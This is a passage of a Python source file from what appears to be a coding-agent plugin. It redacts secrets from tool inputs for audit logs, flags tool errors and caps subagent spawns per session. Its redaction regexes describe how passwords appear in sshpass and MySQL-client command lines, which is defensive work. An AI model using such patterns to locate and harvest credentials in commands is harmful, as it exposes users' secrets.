        rf"(\bsshpass\b(?:\s+(?:-[Pfd](?:\s+|(?=\S)){_SHELL_WORD}|-[evhV]))*\s+-p"
        rf"(?:\s+|(?=\S)))"
        rf"{_SHELL_WORD}"
    ),
]
# The MySQL clients: every ATTACHED `-p<value>` in the command is a password; a bare `-p` prompts,
# and the word after it is a database name, so it stays. The command runs word by word, so a `;`
# or `|` inside a quoted password does not end it.
_MYSQL_COMMAND = re.compile(
    rf"\b(?:mysql|mariadb|mysqldump|mysqladmin|mysqlimport)\b(?:(?:[ \t]|\\\n)+{_SHELL_WORD})*"
)
_MYSQL_PASSWORD = re.compile(rf"(?<=[\s'\"])(-p)(?=\S){_SHELL_WORD}")


def redact_secrets(text: str) -> str:
    """Replace secret-looking substrings with a placeholder (for safe audit logging)."""
    for pattern in _SECRETS:
        text = pattern.sub("[REDACTED]", text)
    for pattern in _SECRET_ARGS:
        text = pattern.sub(r"\1[REDACTED]", text)
    return _MYSQL_COMMAND.sub(
        lambda m: _MYSQL_PASSWORD.sub(r"\1[REDACTED]", m.group(0)), text
    )


def _redact_truncate(value: Any, max_len: int) -> Any:
    """Redact + per-VALUE truncate ``tool_input`` so re-encoding yields VALID JSON (ADR 0052).

    The old approach truncated the whole JSON dump, corrupting long records mid-encoding; here each
    string is redacted then capped, and containers are walked, so `json.dumps` of the result parses
    cleanly and a downstream tool can recover each (capped) field."""
    if isinstance(value, str):
        red = redact_secrets(value)
        return red if len(red) <= max_len else red[:max_len] + "…"
    if isinstance(value, dict):
        return {str(k): _redact_truncate(v, max_len) for k, v in value.items()}
    if isinstance(value, list):
        return [_redact_truncate(v, max_len) for v in value]
    return value  # numbers / bools / None pass through unchanged


def audit_record(
    payload: dict[str, Any], *, max_len: int = 300, ts: str | None = None
) -> dict[str, Any]:
    """Build a compact, secret-redacted audit record from a PostToolUse hook payload. The ``input``
    field is a **valid** JSON string (each ``tool_input`` value redacted + capped, then re-encoded),
    so long records stay machine-readable (ADR 0052). ``ts`` (an ISO timestamp the impure hook
    stamps) is recorded when given, so the audit trail is time-windowable (ADR 0053); pure — the
    caller supplies the clock."""
    tool = str(payload.get("tool_name") or payload.get("tool") or "unknown")[:128]
    tool_input = payload.get("tool_input")
    if not isinstance(tool_input, dict):
        tool_input = {}
    brief = json.dumps(_redact_truncate(tool_input, max_len), sort_keys=True)
    record: dict[str, Any] = {"tool": tool, "input": brief}
    if ts:
        record["ts"] = str(ts)
    if payload.get("session_id"):
        record["session_id"] = str(payload["session_id"])[:128]
    if tool_errored(payload):
        record["error"] = True  # additive: absent on success, so old readers are unaffected
    return record


def gate_unrunnable(output: str) -> bool:
    """True if a fast-gate's combined output shows it could not **run** (missing script / tool /
    file) rather than that the code failed it (ADR 0058). Pure, case-insensitive; used to fail the
    commit-gate OPEN on environment breakage instead of blocking a commit for it."""
    low = (output or "").lower()
    return any(sig in low for sig in _GATE_UNRUNNABLE)


def tool_errored(payload: dict[str, Any]) -> bool:
    """True if a PostToolUse ``payload`` carries a **clear** signal that the tool call failed (ADR
    0058). Conservative — only an explicit signal counts, so a healthy call is never mislabelled:
    a ``tool_response`` dict with ``is_error``/``error`` true, a top-level ``is_error`` flag, or a
    ``tool_response`` string beginning ``Error:``. Pure."""
    if payload.get("is_error") is True:
        return True
    resp = payload.get("tool_response")
    if isinstance(resp, dict):
        return bool(resp.get("is_error") is True or resp.get("error") is True)
    if isinstance(resp, str):
        return resp.lstrip().startswith("Error:")
    return False


# --- budgets: per-session subagent counter -----------------------------------


# The hook `tool_name`s of the tool that spawns a subagent — the budget hook counts exactly these.
# - `Agent`: Claude Code's subagent tool (renamed from `Task` in 2.1.63,
#   https://code.claude.com/docs/en/sub-agents). The docs do not name the hook payload's
#   `tool_name`; a local audit log has 158 `Agent` calls and no `Task` since 2026-11-02, and the
#   budget, keyed on `Task` alone, never fired. `Task` is not counted: the plugin requires a
#   Claude Code from the last month (plugin.json `engines`, ADR 0119), long past the rename.
# - `<namespace>spawn_agent`: Codex CLI, per openai/codex source at rust-v0.173.0. A `spawn_agent`
#   call in the default or `multi_agent_v1` namespace reaches a hook as `spawn_agent` (matcher alias
#   `Agent`; core/src/tools/registry.rs:1273-1281, core/src/tools/hook_names.rs:41-52); in any other
#   namespace the hook name is namespace + name, unseparated (core/src/tools/mod.rs:53-67), e.g.
#   multi-agent v2's default `collaboration` gives `collaborationspawn_agent`, with no alias, and
#   the namespace is configurable (tools/src/indirect_namespace_prefixes.rs:65-81) and may contain
#   `-` (namespace validation, core/src/config/mod.rs:3445-3500). Not exercised against a live
#   Codex here.
# - Never an MCP tool: both hosts name those `mcp__<server>__<tool>`
#   (https://code.claude.com/docs/en/hooks#match-mcp-tools), so `mcp__jobs__spawn_agent` is a
#   server's tool that the prefix pattern alone would take for a spawn.
_CLAUDE_SUBAGENT_TOOL = "Agent"
_CODEX_SPAWN_TOOL = re.compile(r"[A-Za-z0-9_-]*spawn_agent")


def is_subagent_tool(name: object) -> bool:
    """True if a hook payload's ``tool_name`` is a subagent spawn: exactly ``Agent`` (Claude
    Code), or ``spawn_agent`` with an optional ``[A-Za-z0-9_-]`` namespace prefix (Codex
    CLI) — but never an MCP tool (``mcp__…``). Anything else — a near name, a dotted name, a
    non-string — is not. Pure."""
    if not isinstance(name, str) or name.startswith("mcp__"):
        return False
    return name == _CLAUDE_SUBAGENT_TOOL or _CODEX_SPAWN_TOOL.fullmatch(name) is not None


def bump_and_check(counter_path: Path | str, *, soft: int, hard: int) -> Decision:
    """Increment the counter at ``counter_path`` and decide warn/block against soft/hard caps.

    Over ``hard`` -> block; over ``soft`` -> a non-blocking warning that also names the hard cap
    and how many spawns are left before it blocks (41 of 50: 9 more); otherwise ALLOW. The counter
    is a tiny integer file (one per session), so the budget is enforced across hook invocations.
    A counter path that is a symlink is neither read nor written (ADR 0102), so this call counts as
    the first.
    """
    path = Path(counter_path)
    anchor = path.parent
    count = 0
    if state_io.readable(path, anchor):
        try:
            # max(0, ...) so a hand-edited negative value can't silently disarm the cap
            count = max(0, int(path.read_text(encoding="utf-8").strip()))
        except (FileNotFoundError, ValueError):
            count = 0
    count += 1
    try:
        state_io.write_text(path, str(count), anchor=anchor)
    except state_io.StateWriteRefused:
        pass
    if count > hard:
        return Decision(
            True,
            f"blocked: subagent budget exceeded ({count} > hard cap {hard}); raise "
            "subagent_budget.hard in the plugin settings or AGENTIC_FORGE_SUBAGENT_HARD to "
            "allow more",
        )
    if count > soft:
        left = hard - count  # spawns still allowed after this one; the one past ``hard`` blocks
        room = f"{left} more before spawns are blocked" if left else "the next spawn is blocked"
        return Decision(
            False,
            f"warning: {count} subagents this session (soft cap {soft}, hard cap {hard}: {room})",
        )
    return ALLOW
